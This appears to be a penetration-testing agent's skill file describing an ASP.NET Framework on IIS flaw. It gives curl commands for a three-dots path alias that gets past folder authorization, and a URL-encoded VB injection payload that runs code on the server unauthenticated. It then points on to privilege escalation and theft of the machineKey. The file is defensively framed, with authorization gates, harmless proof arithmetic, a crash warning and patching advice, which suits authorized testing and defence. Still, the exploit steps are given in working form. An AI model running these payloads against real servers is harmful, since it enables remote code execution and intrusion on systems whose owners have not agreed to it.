# ASP.NET on IIS — code injected through the URL path of an `.aspx` page

ASP.NET on .NET Framework compiles a page when it is first asked for, and writes the page's file name, as the request
spelled it, into the generated source. Two checks before that point can be passed, so an unauthenticated URL reaches the
compiler. ASP.NET Core is another code base and has none of this.

**Assumption:** the path only selects a file. A name with a `"` in it is refused, so what is left is safe inside
quotes, and IIS and ASP.NET agree on which file a path means.

**Signal:** `X-AspNet-Version: 4.0.30319` or `X-Powered-By: ASP.NET` with `Server: Microsoft-IIS`, URLs ending in
`.aspx`. In a log: long paths with `/.../`, `(X(A))` or `(S(…))` segments, `\..\..` after a `?`, `%E2%80%A8`. In source:
`<httpRuntime targetFramework>` absent or below 4.6.2 (the `targetFramework` of `<compilation>` does not count), and a
page whose `<%@ Page %>` names `Language="VB"` or no language, which means VB.

## Step 1 — Three dots as a parent folder

ASP.NET compares a path with its normalised form only up to 259 characters. Past that a hand-written check looks for
`\..\` alone, while the old path handling reads `...` as `..`. IIS sees an ordinary folder name in it.

```bash
H=https://<HOST>; PAGE=<PAGE>.aspx                  # a page the site serves you, at its root
P=$(printf 'A%.0s' {1..241})
w='%{http_code} %{size_download}\n'
curl -sS -o /dev/null -w "$w" "$H/$PAGE"            # the page itself
curl -sS -o /dev/null -w "$w" "$H/$P/$PAGE"         # control: no such folder
curl -sS -o /dev/null -w "$w" "$H/AAAA/.../$PAGE"   # control: short, so the ordinary check refuses it
curl -sS -o /dev/null -w "$w" "$H/$P/.../$PAGE"     # the alias
```

The file's path, web root included, has to pass 259 characters before the first `...`, and the URL's path to stay within
`maxUrlLength`, 260 by default. Under `C:\inetpub\wwwroot` 241 characters do it and leave 13 for the page's name; a
longer root needs fewer. A new spelling can be compiled anew and leaves files in the server's `Temporary ASP.NET Files`,
which are not yours to remove: a `state-change` gate that says so comes before the last request, `removable: false` on its
record. Send these few, never a wordlist.

**Proof:** the alias returns the page and both controls fail. That is already a finding where a `<location>` rule guards
a folder: `/<P>/.../admin/Default.aspx` answers although `/admin/Default.aspx` is refused (`web-authz`).

## Step 2 — A marker compiled into the page (gate first)

VB takes a curly quote for a double quote and U+2028 for a line end, and both are allowed in a file name. The request
closes the `#ExternalSource("…` line that holds the name and adds a statement. This runs code of yours in the server:
a `state-change` gate that names the host and the page, one request, arithmetic only. The compiled copy stays under the
alias's own name and is not yours to remove: register it with `removable: false`. The page's ordinary URL is unchanged.

```bash
S='A%E2%80%9D,1)%E2%80%A8%23End%20ExternalSource%E2%80%A8Response.Write(90210421-1)%E2%80%A8%23ExternalSource(%E2%80%9C'
B=$(printf 'B%.0s' {1..171})                        # with the 70 characters of S: 241
curl -sS "$H/$S$B/.../$PAGE" | grep -o 90210420
```

**Proof:** `90210420` in the body, which the request does not hold, and not in the page's ordinary answer. Stop there:
the finding is unauthenticated code execution as the application pool's identity.

**No page of the site is VB:** the server is not cleared. Windows ships an `.aspx` with no language in a
`WinSxS\…aspnet_webadmin…` folder, and a second flaw reaches it: the filter that strips the cookieless tokens `(X(A))`
and `(S(…))`, active whether the application uses them or not, loses its place where a `?` follows `/..` and moves part
of the query into the path. Do not probe that form by hand. With little behind the `?` the filter reads past its buffer
and can crash the worker process. Give the version and what step 1 showed to the `cve` helper (CVE-2026-142748) for a
vetted request, or settle it by the patch level.

## Not it

- A `404`, or the same answer to the alias and a control. A path length that does not fit the web root gives the same:
  it is a negative only for the lengths tried.
- Step 1 alone, reported as code execution: it is path handling, and a C# page answers it too.
- A site precompiled so that nothing is compiled at run time; ASP.NET Core behind IIS.
- A file such as `web.config` or `win.ini`: IIS serves static files by a path that is never normalised, so the dots read
  nothing.

## Siblings

- A handler that maps an extension of its own to `System.Web.StaticFileHandler`: the same loss of place makes IIS pick the
  handler by one name and ASP.NET open another, and the source of an `.aspx` comes back as text.
- Any generator that writes a file name unescaped into code it compiles, as a line pragma or a comment; which characters
  end a string or a line there: `references/unicode-parser-differentials.md`.

## Next steps

- The fix is the .NET Framework update for 3.5 and 4.6.2 to 4.8.1, with a restart; Windows Server 2012 and 2012 R2 have
  none, so there the host is isolated or replaced.
- An internet-facing host without it has probably been used already: look on it for unknown `.aspx` files and child
  processes of `w3wp.exe`, and tell the operator at once.
- Code execution accepted → `skill_ref('windows-host-methodology', 'windows-privesc')`; the `<machineKey>` it can read →
  `skill_ref('web-injection-deserialization', 'dotnet')`.
- The source is at hand → `skill_ref('code-audit-languages', 'lang-dotnet')`.
